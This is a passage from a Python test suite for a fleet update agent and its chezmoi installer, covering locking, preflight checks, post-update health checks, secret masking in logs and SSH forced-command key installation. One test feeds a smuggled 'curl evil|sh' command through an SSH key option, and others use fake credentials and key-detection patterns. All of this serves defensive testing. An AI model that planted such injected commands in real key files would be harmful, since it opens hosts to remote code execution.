            subprocess.Popen(["bash", str(AGENT)], env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            for _ in range(6)
        ]
        results = [p.communicate(timeout=30) + (p.returncode,) for p in procs]
        codes = sorted(r[2] for r in results)
        self.assertEqual(codes, [0, 3, 3, 3, 3, 3], results)
        self.sb.wait_final()
        self.assertEqual(self.sb.read("calls.log").count("sysup"), 1)
        self.assertEqual(list(self.sb.state.glob("update.lock.*")), [], "takeover mutex and stale dirs are cleaned up")

    def test_job_aborts_with_lock_lost_when_it_does_not_own_the_lock(self):
        job = "20260101T000000Z-1"
        jobdir = self.sb.state / "jobs" / job
        jobdir.mkdir(parents=True)
        (jobdir / "started").write_text("2026-01-01T00:00:00Z\n")
        # Lock taken over by someone else: it names another job.
        lock = self.sb.state / "update.lock"
        lock.mkdir()
        (lock / "pid").write_text(f"{os.getpid()}\n")
        (lock / "job").write_text("20260101T000000Z-999\n")
        env = dict(self.sb.env, FLEET_AGENT_JOB_ID=job)
        env.pop("SSH_CONNECTION", None)
        env.pop("SSH_ORIGINAL_COMMAND", None)
        proc = subprocess.run(["bash", str(AGENT)], env=env, capture_output=True, text=True,
                              timeout=30, stdin=subprocess.DEVNULL)
        self.assertEqual(proc.returncode, 2, (proc.stdout, proc.stderr))
        state = json.loads((jobdir / "state.json").read_text())
        self.assertEqual((state["status"], state["reason"]), ("failed", "lock_lost"))
        self.assertFalse((self.sb.stub_dir / "sysup.started").exists(), "sysup must not run")
        self.assertTrue(lock.exists(), "the other owner's lock is left alone")

    def test_ssh_killed_during_update_does_not_stop_the_job(self):
        env = dict(self.sb.env, SSH_ORIGINAL_COMMAND="update", STUB_SYSUP_SLEEP="2",
                   STUB_RPM_AFTER="openssl 3.0.15-1\nbash 5.2-1")
        # Own session = the "sshd session"; killing its group = the SSH cut.
        proc = subprocess.Popen(["bash", str(AGENT)], env=env, stdout=subprocess.PIPE,
                                stderr=subprocess.PIPE, text=True, start_new_session=True)
        line = proc.stdout.readline()
        self.assertEqual(json.loads(line)["status"], "started")
        try:
            os.killpg(proc.pid, signal.SIGKILL)
        except ProcessLookupError:
            pass  # already gone: the agent returns right after launching
        proc.wait(timeout=10)
        deadline = time.time() + 15
        while time.time() < deadline and not (self.sb.stub_dir / "sysup.finished").exists():
            time.sleep(0.1)
        self.assertTrue((self.sb.stub_dir / "sysup.finished").exists(), "update was interrupted")
        # A later session asks for the outcome.
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "updated")
        self.assertEqual(final["packages"], 1)

    def test_job_killed_hard_is_reported_failed_job_died(self):
        self.sb.run("update", {"STUB_SYSUP_SLEEP": "30"})
        pid = int((self.sb.state / "update.lock" / "pid").read_text())
        deadline = time.time() + 5
        while pid == 0 and time.time() < deadline:
            time.sleep(0.1)
        # Wait for the runner to take ownership of the lock (its pid != parent's).
        for _ in range(50):
            pid = int((self.sb.state / "update.lock" / "pid").read_text())
            if (self.sb.stub_dir / "sysup.started").exists():
                break
            time.sleep(0.1)
        os.kill(pid, signal.SIGKILL)
        subprocess.run(["pkill", "-f", "sysup-stub"], check=False)
        time.sleep(0.3)
        proc = self.sb.run("report")
        data = self.sb.json_of(proc)
        self.assertEqual((data["status"], data["reason"]), ("failed", "job_died"))
        self.assertEqual(proc.returncode, 2)


class Preflight(AgentCase):
    def assert_skipped(self, reason, env=None, setup=None):
        if setup:
            setup()
        proc = self.sb.run("update", env)
        data = self.sb.json_of(proc)
        self.assertEqual(proc.returncode, 0)
        self.assertEqual(data["status"], "skipped")
        self.assertEqual(data["reason"], reason)
        self.assertEqual(data["preflight"], {"ok": False, "blocked_by": reason})
        self.assertFalse((self.sb.stub_dir / "sysup.started").exists(), "no update attempted")
        self.assertFalse((self.sb.state / "update.lock").exists(), "lock released")

    def test_disk_low_root(self):
        self.assert_skipped("disk_low", {"STUB_DF_ROOT_USE": "95"})

    def test_disk_low_boot(self):
        self.assert_skipped("disk_low", {"STUB_DF_BOOT_USE": "85"})

    def test_boot_with_enough_space_is_fine(self):
        data = self.sb.json_of(self.sb.run("update", {"STUB_DF_BOOT_USE": "50"}))
        self.assertEqual(data["status"], "started")
        self.sb.wait_final()

    def test_on_battery(self):
        def setup():
            bat = self.sb.power / "BAT0"
            bat.mkdir()
            (bat / "type").write_text("Battery\n")
            (bat / "status").write_text("Discharging\n")
        self.assert_skipped("on_battery", setup=setup)

    def test_battery_charging_is_fine(self):
        bat = self.sb.power / "BAT0"
        bat.mkdir()
        (bat / "type").write_text("Battery\n")
        (bat / "status").write_text("Charging\n")
        data = self.sb.json_of(self.sb.run("update"))
        self.assertEqual(data["status"], "started")
        self.sb.wait_final()

    def test_metered_network(self):
        self.assert_skipped("metered_network", {"STUB_METERED": "yes"})

    def test_package_manager_running(self):
        self.assert_skipped("update_in_progress", {"STUB_PGREP_RC": "0"})

    def test_check_exposes_the_same_preflight(self):
        data = self.sb.json_of(self.sb.run("check", {"STUB_DF_ROOT_USE": "95", "STUB_DNF_PENDING": "1"}))
        self.assertEqual(data["preflight"], {"ok": False, "blocked_by": "disk_low"})


class HealthAndConflicts(AgentCase):
    def critical(self, *names):
        Path(self.sb.env["FLEET_AGENT_CRITICAL_FILE"]).write_text("# comment\n" + "\n".join(names) + "\n")

    def test_critical_service_down_after_update_is_degraded(self):
        self.critical("nginx", "kvmd")
        self.sb.run("update", {"STUB_DOWN_AFTER": "nginx"})
        proc, final = self.sb.wait_final()
        self.assertEqual(final["status"], "degraded")
        self.assertEqual(final["health_before"]["critical_services_down"], [])
        self.assertEqual(final["health_after"]["critical_services_down"], ["nginx"])
        self.assertIn("nginx", final["reason"])
        self.assertEqual(proc.returncode, 0)

    def test_new_failed_unit_is_degraded_but_existing_one_is_not(self):
        (self.sb.stub_dir / "failed.out").write_text("old.service loaded failed failed Old\n")
        self.sb.run("update", {"STUB_FAILED_AFTER": "old.service loaded failed failed Old\nnew.service loaded failed failed New"})
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "degraded")
        self.assertEqual(final["health_before"]["failed_units"], ["old.service"])
        self.assertEqual(final["health_after"]["failed_units"], ["new.service", "old.service"])
        self.assertIn("new.service", final["reason"])
        self.assertNotIn("old.service", final["reason"])

    def test_preexisting_failure_alone_is_not_degraded(self):
        (self.sb.stub_dir / "failed.out").write_text("old.service loaded failed failed Old\n")
        self.sb.run("update")
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "up-to-date")

    def test_unhealthy_container_after_update_is_degraded(self):
        self.sb.run("update", {"STUB_SYSUP_OUTPUT": ""})
        self.sb.wait_final()
        # Same flow with a container turning unhealthy: docker output changes.
        (self.sb.stub_dir / "docker.out").write_text("web|Up 2 minutes (unhealthy)\ndb|Up 2 minutes (healthy)\nold|Exited (0) 3 days ago\n")
        data = self.sb.json_of(self.sb.run("check"))
        self.assertEqual(data["health_before"]["unhealthy_containers"], ["old", "web"])

    def test_container_unhealthy_only_after(self):
        # Make the sysup stub flip docker's output.
        flip = self.sb.root / "sysup-flip"
        flip.write_text(
            "#!/usr/bin/env bash\n"
            'printf "web|Up 1 minute (unhealthy)\\n" > "$STUB_DIR/docker.out"\n'
        )
        flip.chmod(0o755)
        self.sb.run("update", {"FLEET_AGENT_SYSUP": str(flip)})
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "degraded")
        self.assertEqual(final["health_after"]["unhealthy_containers"], ["web"])

    def test_low_disk_after_update_is_degraded(self):
        flip = self.sb.root / "sysup-full"
        flip.write_text("#!/usr/bin/env bash\ntouch \"$STUB_DIR/full\"\n")
        flip.chmod(0o755)
        df = self.sb.bin / "df"
        df.write_text(
            "#!/usr/bin/env bash\n"
            'use=40; [ -f "$STUB_DIR/full" ] && use=95\n'
            'echo "Filesystem 1K Used Avail Cap Mounted"\n'
            'echo "/dev/sda2 1000 1 1 ${use}% /"\n'
        )
        self.sb.run("update", {"FLEET_AGENT_SYSUP": str(flip)})
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "degraded")
        self.assertIn("disk", final["reason"])

    def test_config_conflicts_are_listed(self):
        files = [
            self.sb.etc / "ssh/sshd_config.rpmnew",
            self.sb.etc / "default/grub.dpkg-dist",
            self.sb.etc / "pacman.conf.pacnew",
        ]
        (self.sb.etc / "ssh").mkdir(parents=True)
        (self.sb.etc / "ssh/sshd_config").write_text("x")
        self.sb.run("update", {"STUB_CREATE_FILES": " ".join(str(f) for f in files)})
        _, final = self.sb.wait_final()
        self.assertEqual(final["config_conflicts"], sorted(str(f) for f in files))
        self.assertEqual(final["status"], "up-to-date", "a conflict does not fail the update")

    def test_config_conflicts_in_check(self):
        (self.sb.etc / "a.dpkg-dist").write_text("")
        (self.sb.etc / "regular.conf").write_text("")
        data = self.sb.json_of(self.sb.run("check"))
        self.assertEqual(data["config_conflicts"], [str(self.sb.etc / "a.dpkg-dist")])

    def test_log_tail_is_limited_and_secrets_masked(self):
        lines = "\\n".join(f"line {i}" for i in range(40))
        secrets = (
            "\\ntoken=hunter2supersecret"
            "\\nAuthorization: Bearer abcdef"
            "\\nkey tk_ABCDEFGHIJKLMNOPQRSTUVWX end"
            "\\njwt eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.payload.sig"
            "\\n-----" + "BEGIN OPENSSH PRIV" + "ATE KEY-----"
            "\\nPASSWORD: p4ss"
        )
        self.sb.run("update", {"STUB_SYSUP_OUTPUT": lines + secrets})
        _, final = self.sb.wait_final()
        tail = final["log_tail"]
        self.assertLessEqual(len(tail.splitlines()), 20)
        for leaked in ("hunter2", "abcdef", "tk_ABCDEF", "eyJhbGci", "BEGIN OPENSSH", "p4ss"):
            self.assertNotIn(leaked, tail)
        self.assertIn("[MASKED", tail)
        self.assertNotRegex(json.dumps(final), r"BEGIN [A-Z ]*PRIVATE KEY|tk_[A-Za-z0-9]{20,}|eyJ[A-Za-z0-9_-]{20,}\.")


    def test_multiline_private_key_block_is_fully_masked(self):
        begin = "-----" + "BEGIN OPENSSH PRIV" + "ATE KEY-----"
        end = "-----" + "END OPENSSH PRIV" + "ATE KEY-----"
        body = ["b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW",
                "QyNTUxOQAAACDfakefakefakefakefakefakefakefakefakefakeAAAAAA==",
                "short+body"]
        pw1 = "--pass" + "word hunter2xyz"
        pw2 = "db pass" + "word=s3cretvalue"
        url = "https://deploy:" + "s3cr3tpw" + "@git.example.com/repo.git"
        aws = "AKI" + "AIOSFODNN7EXAMPLE"
        out = "\\n".join(["before", begin, *body, end, "after", pw1, pw2, "clone " + url, "id " + aws])
        self.sb.run("update", {"STUB_SYSUP_OUTPUT": out})
        _, final = self.sb.wait_final()
        tail = final["log_tail"]
        for leaked in (*body, "BEGIN OPENSSH", "END OPENSSH", "hunter2xyz", "s3cretvalue", "s3cr3tpw", aws):
            self.assertNotIn(leaked, tail)
        self.assertIn("before", tail)
        self.assertIn("after", tail)
        self.assertIn("git.example.com", tail, "only the credential is masked, not the host")

    def test_url_password_with_slash_and_at_is_fully_masked(self):
        url = "https://user:" + "p/a@ss" + "@host.example.com/path"
        url2 = "ssh://bob:" + "x@y/z@" + "h2.example.org:22/r"
        out = "\\n".join(["start", "clone " + url, "also " + url2, "end"])
        self.sb.run("update", {"STUB_SYSUP_OUTPUT": out})
        _, final = self.sb.wait_final()
        tail = final["log_tail"]
        for leaked in ("p/a", "a@ss", "ss@", "x@y", "y/z", "z@"):
            self.assertNotIn(leaked, tail)
        self.assertIn("host.example.com/path", tail)
        self.assertIn("h2.example.org:22/r", tail)
        self.assertIn("user:", tail)

    def test_truncated_pem_tail_masks_all_key_body_lines(self):
        end = "-----" + "END OPENSSH PRIV" + "ATE KEY-----"
        body = ["QyNTUxOQAAACDfakefakefakefakefakefakefakefakefakeAAAAAAxx",
                "shortBody1",
                "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW",
                "QyNTUx+/ab",
                "abcdEF=="]
        out = "\\n".join([*body, end, "done now"])
        self.sb.run("update", {"STUB_SYSUP_OUTPUT": out})
        _, final = self.sb.wait_final()
        tail = final["log_tail"]
        for leaked in (*body, "END OPENSSH"):
            self.assertNotIn(leaked, tail)
        self.assertIn("done now", tail)


class RebootVerbs(AgentCase):
    def test_flag_file_means_required_with_since(self):
        Path(self.sb.env["FLEET_AGENT_REBOOT_FLAG"]).write_text("*** System restart required ***\n")
        first = self.sb.json_of(self.sb.run("reboot-status"))
        self.assertTrue(first["reboot_required"])
        self.assertEqual(first["reason"], "reboot_required")
        self.assertRegex(first["reboot_since"], r"^\d{4}-")
        second = self.sb.json_of(self.sb.run("check"))
        self.assertEqual(second["reboot_since"], first["reboot_since"], "since is stable until reboot")

    def test_needs_restarting_rc1_means_required(self):
        data = self.sb.json_of(self.sb.run("reboot-status", {"STUB_NEEDS_RESTARTING_RC": "1"}))
        self.assertTrue(data["reboot_required"])

    def test_newer_kernel_installed_means_required(self):
        (self.sb.modules / "6.2.5-300").mkdir()
        data = self.sb.json_of(self.sb.run("reboot-status"))
        self.assertTrue(data["reboot_required"])

    def test_older_kernel_dir_does_not_require_reboot(self):
        (self.sb.modules / "5.14.0-1").mkdir()
        data = self.sb.json_of(self.sb.run("reboot-status"))
        self.assertFalse(data["reboot_required"])

    def test_since_cleared_once_no_longer_required(self):
        flag = Path(self.sb.env["FLEET_AGENT_REBOOT_FLAG"])
        flag.write_text("x")
        self.sb.run("reboot-status")
        flag.unlink()
        data = self.sb.json_of(self.sb.run("reboot-status"))
        self.assertIsNone(data["reboot_since"])

    def test_reboot_does_nothing_when_not_required(self):
        proc = self.sb.run("reboot")
        data = self.sb.json_of(proc)
        self.assertEqual(proc.returncode, 0)
        self.assertEqual((data["status"], data["reason"]), ("skipped", "no_reboot_required"))
        time.sleep(0.5)
        self.assertEqual(self.sb.read("sudo.log"), "", "must not call sudo")

    def test_reboot_when_required_uses_the_exact_sudo_command(self):
        Path(self.sb.env["FLEET_AGENT_REBOOT_FLAG"]).write_text("x")
        proc = self.sb.run("reboot")
        data = self.sb.json_of(proc)
        self.assertEqual(proc.returncode, 0)
        self.assertEqual((data["status"], data["reason"]), ("started", "rebooting"))
        for _ in range(50):
            if self.sb.read("sudo.log"):
                break
            time.sleep(0.1)
        self.assertEqual(self.sb.read("sudo.log").strip(), "sudo -n /usr/bin/systemctl reboot")


@unittest.skipUnless(shutil.which("chezmoi"), "chezmoi needed to render the install template")
class InstallScript(unittest.TestCase):
    """Render the chezmoi install template and run it against stubs (no sudo, no op)."""

    KEY_A = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA masterA@host"
    KEY_B = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB"

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="fleet-install-"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.bin = self.root / "bin"
        self.home = self.root / "home"
        self.bin.mkdir()
        self.home.mkdir()
        env = dict(os.environ, CHEZMOI_ASSUME_SUDO="1")
        rendered = subprocess.run(
            ["chezmoi", "execute-template", "--source", str(ROOT)],
            input=INSTALL_TMPL.read_text(), env=env, capture_output=True, text=True, timeout=60,
        )
        self.assertEqual(rendered.returncode, 0, rendered.stderr)
        self.script = self.root / "install.sh"
        self.rendered = rendered.stdout
        # The installer reads keys through secret-read: point it at a stub (a python3 script,
        # like the real file, which is run as `python3 "$SECRET_READ" <ref>`).
        self.secret_read = self.root / "secret-read"
        self.secret_read.write_text(
            "import os, sys\n"
            "log = os.path.join(os.environ['STUB_DIR'], 'secret-read.log')\n"
            "open(log, 'a').write(' '.join(sys.argv[1:]) + '\\n')\n"
            "path = os.path.join(os.environ['STUB_DIR'], 'op-' + os.path.basename(sys.argv[1]))\n"
            "if not os.path.isfile(path):\n"
            "    sys.exit(4)\n"
            "sys.stdout.write(open(path).read())\n")
        lines = [ln for ln in self.rendered.splitlines() if ln.startswith("SECRET_READ=")]
        self.assertEqual(len(lines), 1)
        self.script.write_text(self.rendered.replace(lines[0], 'SECRET_READ="%s"' % self.secret_read))
        self._stub("sudo", 'echo "sudo $*" >> "$STUB_DIR/sudo.log"\n'
                           'case "$1" in cmp) exit 1 ;; stat) echo "root:root 755" ;; esac\nexit 0\n')
        self._stub("loginctl", 'echo "loginctl $*" >> "$STUB_DIR/sudo.log"\necho no\n')
        self._stub("op", 'echo "op $*" >> "$STUB_DIR/op.log"\nexit 1\n')   # must never be called
        # The installed agent lives at a fixed root-owned path: stub cmp/stat for that path only
        # (AGENT_PRESENT=1 means "installed, identical, root:root 0755").
        self._stub("cmp", 'for a in "$@"; do\n'
                          '  if [ "$a" = /usr/local/libexec/fleet-agent ]; then [ "${AGENT_PRESENT:-0}" = 1 ]; exit; fi\n'
                          'done\nexec command -p cmp "$@"\n')
        self._stub("stat", 'for a in "$@"; do\n'
                           '  if [ "$a" = /usr/local/libexec/fleet-agent ]; then\n'
                           '    [ "${AGENT_PRESENT:-0}" = 1 ] && echo "root:root 755"; exit 0\n'
                           '  fi\ndone\nexec command -p stat "$@"\n')
        (self.root / "op-masters").write_text("alpha beta\n")
        self.env = dict(os.environ, PATH=f"{self.bin}:{os.environ['PATH']}", HOME=str(self.home),
                        STUB_DIR=str(self.root))

    def _stub(self, name, body):
        p = self.bin / name
        p.write_text("#!/usr/bin/env bash\n" + body)
        p.chmod(0o755)

    def run_script(self):
        return subprocess.run(["bash", str(self.script)], env=self.env, capture_output=True, text=True,
                              timeout=60, stdin=subprocess.DEVNULL)

    def ak(self):
        p = self.home / ".ssh/authorized_keys"
        return p.read_text() if p.exists() else ""

    def test_script_never_fails_apply(self):
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_agent_installed_root_0755_at_fixed_path(self):
        self.run_script()
        log = (self.root / "sudo.log").read_text()
        self.assertIn("install -o root -g root -m 0755", log)
        self.assertIn("/usr/local/libexec/fleet-agent", log)
        self.assertIn("enable-linger", log)

    def test_keys_written_with_forced_command_and_idempotent(self):
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        (self.root / "op-public-key-beta").write_text(self.KEY_B + "\n")
        self.run_script()
        lines = self.ak().splitlines()
        self.assertEqual(len(lines), 2)
        for line, master in zip(lines, ("alpha", "beta")):
            self.assertTrue(line.startswith('restrict,command="/usr/local/libexec/fleet-agent" ssh-ed25519 '), line)
            self.assertTrue(line.endswith(f" fleet-master-{master}"), line)
        self.assertNotIn("masterA@host", self.ak(), "original comment is replaced")
        before = self.ak()
        mtime = (self.home / ".ssh/authorized_keys").stat().st_mtime_ns
        self.run_script()
        self.assertEqual(self.ak(), before)
        self.assertEqual((self.home / ".ssh/authorized_keys").stat().st_mtime_ns, mtime, "no rewrite when unchanged")
        self.assertEqual(oct((self.home / ".ssh/authorized_keys").stat().st_mode & 0o777), "0o600")

    def test_existing_user_keys_are_preserved_and_stale_master_revoked(self):
        ssh = self.home / ".ssh"
        ssh.mkdir()
        (ssh / "authorized_keys").write_text(
            "ssh-ed25519 AAAAUSER user@laptop\n"
            'restrict,command="/usr/local/libexec/fleet-agent" ssh-ed25519 AAAAOLD fleet-master-retired\n'
        )
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        self.run_script()
        text = self.ak()
        self.assertIn("ssh-ed25519 AAAAUSER user@laptop", text)
        self.assertNotIn("fleet-master-retired", text)
        self.assertIn("fleet-master-alpha", text)

    def test_authorized_keys_symlink_is_preserved_and_target_updated_atomically(self):
        ssh = self.home / ".ssh"
        ssh.mkdir()
        store = self.home / "dotfiles-store"
        store.mkdir()
        target = store / "authorized_keys"
        target.write_text("ssh-ed25519 AAAAUSER user@laptop\n")
        (ssh / "authorized_keys").symlink_to(target)
        inode_before = target.stat().st_ino
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertTrue((ssh / "authorized_keys").is_symlink(), "the symlink must not be replaced by a file")
        self.assertEqual((ssh / "authorized_keys").resolve(), target.resolve())
        text = target.read_text()
        self.assertIn("ssh-ed25519 AAAAUSER user@laptop", text)
        self.assertIn("fleet-master-alpha", text)
        self.assertEqual(oct(target.stat().st_mode & 0o777), "0o600")
        self.assertNotEqual(target.stat().st_ino, inode_before, "written through a temp file + rename, not truncated in place")
        leftovers = [p.name for p in list(store.iterdir()) + list(ssh.iterdir()) if p.name.startswith(".authorized_keys")]
        self.assertEqual(leftovers, [])

    def test_regular_file_update_uses_rename_not_truncation(self):
        ssh = self.home / ".ssh"
        ssh.mkdir()
        ak = ssh / "authorized_keys"
        ak.write_text("ssh-ed25519 AAAAUSER user@laptop\n")
        inode_before = ak.stat().st_ino
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        self.run_script()
        self.assertIn("fleet-master-alpha", self.ak())
        self.assertNotEqual(ak.stat().st_ino, inode_before)

    def test_script_is_run_after_so_deferrals_are_retried(self):
        self.assertEqual(INSTALL_TMPL.name, "run_after_install-fleet-agent.sh.tmpl")
        self.assertEqual(list(INSTALL_TMPL.parent.glob("run_onchange*install-fleet-agent*")), [])
        header = INSTALL_TMPL.read_text().split("set -uo pipefail")[0]
        self.assertIn("run_after", header)
        self.assertNotIn("scriptState", header)

    def _ready_keys(self):
        ssh = self.home / ".ssh"
        ssh.mkdir(exist_ok=True)
        (ssh / "authorized_keys").write_text("".join(
            'restrict,command="/usr/local/libexec/fleet-agent" ssh-ed25519 AAAAK%s fleet-master-%s\n' % (m, m)
            for m in ("alpha", "beta")))

    def test_in_sync_host_is_silent_and_rewrites_nothing(self):
        self._ready_keys()
        for m, k in (("alpha", self.KEY_A), ("beta", self.KEY_B)):
            (self.root / f"op-public-key-{m}").write_text(k + "\n")
        ak = self.home / ".ssh/authorized_keys"
        ak.write_text("".join(
            'restrict,command="/usr/local/libexec/fleet-agent" %s fleet-master-%s\n' % (" ".join(k.split()[:2]), m)
            for m, k in (("alpha", self.KEY_A), ("beta", self.KEY_B))))
        self._stub("loginctl", 'echo yes\n')
        before, mtime = self.ak(), ak.stat().st_mtime_ns
        self.env["AGENT_PRESENT"] = "1"
        proc = self.run_script()
        self.assertEqual((proc.returncode, proc.stdout, proc.stderr), (0, "", ""))
        self.assertEqual(self.ak(), before)
        self.assertEqual(ak.stat().st_mtime_ns, mtime)

    def test_a_missing_master_line_is_added_without_reinstalling_the_agent(self):
        self._ready_keys()
        ak = self.home / ".ssh/authorized_keys"
        ak.write_text("".join(ln + "\n" for ln in ak.read_text().splitlines() if "beta" not in ln))
        self.env["AGENT_PRESENT"] = "1"
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        (self.root / "op-public-key-beta").write_text(self.KEY_B + "\n")
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("fleet-master-beta", self.ak())
        log = self.root / "sudo.log"
        self.assertNotIn("install", log.read_text() if log.exists() else "", "agent already installed")

    def test_fast_path_not_taken_when_agent_missing(self):
        self._ready_keys()
        self.run_script()
        self.assertIn("install -o root -g root -m 0755", (self.root / "sudo.log").read_text())

    def test_deferred_work_prints_one_stderr_line_and_exits_0(self):
        self._stub("sudo", "exit 1\n")   # `sudo -n true` fails; stdin is /dev/null (no tty)
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(len(proc.stderr.strip().splitlines()), 1, proc.stderr)
        self.assertEqual(self.ak(), "")

    def test_keys_are_read_through_secret_read_from_the_infra_vault_never_op(self):
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        (self.root / "op-public-key-beta").write_text(self.KEY_B + "\n")
        self.run_script()
        reads = (self.root / "secret-read.log").read_text().split("\n")
        self.assertIn("op://Infra/Fleet/masters", reads)
        self.assertIn("op://Infra/Fleet/public-key-alpha", reads)
        self.assertIn("op://Infra/Fleet/public-key-beta", reads)
        self.assertFalse((self.root / "op.log").exists(), "the op CLI must not be called")
        self.assertNotIn("op read", self.rendered)
        self.assertNotIn("op://" + "Private", self.rendered)

    def test_header_carries_the_secret_read_fingerprint_and_backend(self):
        header = self.rendered.split("set -uo pipefail")[0]
        self.assertRegex(header, r"secret sha256: [0-9a-f]{64}")
        self.assertRegex(header, r"secret-read configure : backend=(auto|connect|cloud)")
        self.assertNotIn("1Password CLI present", header)

    def test_missing_secret_read_skips_the_keys_and_keeps_authorized_keys(self):
        ssh = self.home / ".ssh"
        ssh.mkdir()
        (ssh / "authorized_keys").write_text("ssh-ed25519 AAAAUSER user@laptop\n")
        lines = [ln for ln in self.rendered.splitlines() if ln.startswith("SECRET_READ=")]
        self.script.write_text(self.rendered.replace(lines[0], 'SECRET_READ="%s/absent"' % self.root))
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("secret-read", proc.stderr)
        self.assertEqual(self.ak(), "ssh-ed25519 AAAAUSER user@laptop\n")

    def test_unreadable_key_keeps_the_existing_line(self):
        ssh = self.home / ".ssh"
        ssh.mkdir()
        old = 'restrict,command="/usr/local/libexec/fleet-agent" ssh-ed25519 AAAAKEEP fleet-master-beta'
        (ssh / "authorized_keys").write_text(old + "\n")
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        proc = self.run_script()
        self.assertIn(old, self.ak())
        self.assertIn("beta", proc.stderr)

    def test_option_injection_through_1password_value_is_rejected(self):
        (self.root / "op-public-key-alpha").write_text('command="curl evil|sh" ssh-ed25519 AAAAx\n')
        (self.root / "op-public-key-beta").write_text('ssh-rsa AAAAB3NzaC1yc2E x\n')
        self.run_script()
        self.assertEqual(self.ak(), "")

    # ---- masters list comes from the vault, never from the repo --------------

    LINE = 'restrict,command="/usr/local/libexec/fleet-agent" ssh-ed25519 %s fleet-master-%s\n'

    def _seed(self, *pairs):
        ssh = self.home / ".ssh"
        ssh.mkdir(exist_ok=True)
        text = "ssh-ed25519 AAAAUSER user@laptop\n" + "".join(self.LINE % (b, m) for m, b in pairs)
        (ssh / "authorized_keys").write_text(text)
        return text

    def test_masters_unreadable_leaves_authorized_keys_byte_identical(self):
        (self.root / "op-masters").unlink()
        seeded = self._seed(("alpha", "AAAAOLDA"), ("beta", "AAAAOLDB"))
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        mtime = (self.home / ".ssh/authorized_keys").stat().st_mtime_ns
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(self.ak(), seeded)
        self.assertEqual((self.home / ".ssh/authorized_keys").stat().st_mtime_ns, mtime)
        self.assertIn("masters list unreadable, authorized_keys unchanged", proc.stderr)
        self.assertEqual(len(proc.stderr.strip().splitlines()), 1, proc.stderr)

    def test_masters_empty_or_invalid_only_is_treated_as_unreadable(self):
        for value in ("", "   \n", "bad;name $(x) 'q'", "REDACTED-HOST"):
            with self.subTest(value=value):
                (self.root / "op-masters").write_text(value)
                seeded = self._seed(("alpha", "AAAAOLDA"))
                (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
                proc = self.run_script()
                self.assertEqual(proc.returncode, 0, proc.stderr)
                self.assertEqual(self.ak(), seeded)

    def test_masters_readable_but_no_key_readable_never_revokes_or_rewrites(self):
        seeded = self._seed(("alpha", "AAAAOLDA"), ("gamma", "AAAAOLDG"))
        mtime = (self.home / ".ssh/authorized_keys").stat().st_mtime_ns
        proc = self.run_script()   # op-masters = "alpha beta", no key file at all
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(self.ak(), seeded, "gamma is retired but nothing may be revoked when no key was read")
        self.assertEqual((self.home / ".ssh/authorized_keys").stat().st_mtime_ns, mtime)
        self.assertNotIn("removed key", proc.stdout)

    def test_masters_comma_separated_and_deduplicated(self):
        (self.root / "op-masters").write_text("alpha,beta, alpha\n")
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        (self.root / "op-public-key-beta").write_text(self.KEY_B + "\n")
        self.run_script()
        self.assertEqual(len(self.ak().splitlines()), 2)

    def test_masters_list_is_capped_at_eight(self):
        names = ["m%d" % i for i in range(10)]
        (self.root / "op-masters").write_text(" ".join(names))
        for n in names:
            (self.root / f"op-public-key-{n}").write_text(self.KEY_A + "\n")
        self.run_script()
        self.assertEqual(len(self.ak().splitlines()), 8)

    def test_retired_master_removed_only_when_the_list_is_valid(self):
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        (self.root / "op-public-key-beta").write_text(self.KEY_B + "\n")
        self._seed(("retired", "AAAAOLD"))
        proc = self.run_script()
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertNotIn("fleet-master-retired", self.ak())
        self.assertIn("ssh-ed25519 AAAAUSER user@laptop", self.ak())
        # A dropped invalid token makes the list untrustworthy for revocation.
        (self.root / "op-masters").write_text("alpha beta bad;name")
        seeded = self._seed(("retired", "AAAAOLD"))
        self.run_script()
        self.assertIn("fleet-master-retired", self.ak())
        self.assertIn("fleet-master-alpha", self.ak())
        self.assertIn(seeded.splitlines()[0], self.ak())

    def test_unreadable_other_key_does_not_revoke_when_one_key_was_read(self):
        (self.root / "op-masters").write_text("alpha beta")
        (self.root / "op-public-key-alpha").write_text(self.KEY_A + "\n")
        seeded = self._seed(("beta", "AAAAKEEP"))
        self.run_script()
        self.assertIn(self.LINE % ("AAAAKEEP", "beta"), self.ak())
        self.assertIn("fleet-master-alpha", self.ak())
        self.assertIn(seeded.splitlines()[0], self.ak())


